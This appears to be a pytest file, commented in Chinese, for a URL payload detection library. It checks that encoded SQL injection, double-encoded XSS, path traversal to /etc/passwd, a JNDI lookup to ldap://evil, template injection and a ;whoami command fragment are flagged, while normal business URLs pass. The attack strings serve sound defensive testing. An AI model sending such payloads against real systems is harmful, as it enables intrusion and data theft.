"""URL 载荷特征库（url_payload）的边界：该命中的要命中，正常业务要放过。

这组测试的正向用例都带「编码 / 注释 / 参数分离」的真实形状——真实设备日志里
几乎没有明文 ``union select``，只在测试里手写明文会让这条链路看起来永远绿。
"""
from __future__ import annotations

import pytest

from app.services import url_payload


def _labels(url: str, query: str = "") -> set[str]:
    return {hit.label for hit in url_payload.scan(url, query)}


def test_union_select_survives_comment_and_encoding():
    hits = url_payload.scan("/item?id=1%20union%2F**%2Fselect%201,2,3")
    assert "union_select" in {h.label for h in hits}
    assert all(h.category == "sqli" for h in hits if h.label == "union_select")


def test_tautology_and_time_based():
    assert "tautology" in _labels("/login?user=admin' or '1'='1")
    assert "time_based" in _labels("/item?id=1 and sleep(5)")


def test_xss_double_encoded():
    """%253Cscript → 两次解码才出 <script；只解一次会漏。"""
    assert "script_tag" in _labels("/search?q=%253Cscript%253Ealert(1)%253C/script%253E")


def test_traversal_needs_two_segments():
    assert "traversal" in _labels("/download?file=../../../../etc/passwd")
    # 单个 ../ 是正常相对路径，不判
    assert "traversal" not in _labels("/download?file=../report.pdf")


def test_jndi_and_ssti():
    assert "jndi" in _labels("/api?x=${jndi:ldap://evil/a}")
    assert "ssti" in _labels("/page?name={{7*7}}")


def test_query_column_alone_is_scanned():
    """WAF 的 r_url 只有路径，参数在 query 列——只判 url 会永远看不到载荷。"""
    assert "union_select" in _labels("/item", "id=1 union select 1,2")


def test_business_search_words_pass():
    """搜索框里打 select / 下载带 ../ / 外链跳转，都不能命中断言。"""
    assert not _labels("/search?q=select")
    assert not _labels("/download?file=report-2026.pdf")
    assert not _labels("/login?next=https%3A%2F%2Fexample.com%2Fhome")
    assert not _labels("/api?callback=onload")


def test_hits_capped_and_evidence_readable():
    hits = url_payload.scan(
        "/x?a=<script>alert(1)</script>&b=union select 1 from t&c=${jndi:ldap://e/a}"
        "&d=../../etc/passwd&e=;whoami&f={{7*7}}")
    assert len(hits) <= url_payload.MAX_HITS
    assert all(h.snippet and len(h.snippet) <= url_payload.SNIPPET_MAX for h in hits)


def test_short_url_ignored():
    assert url_payload.scan("/?a=1") == []


@pytest.mark.parametrize("raw,expected", [
    ("/search?q=hello%20world", "/search?q=hello world"),
    ("/x?a=%253Cb%253E", "/x?a=<b>"),
    ("/x?a=1/**/2", "/x?a=1 2"),
])
def test_decode(raw, expected):
    assert url_payload.decode(raw) == expected
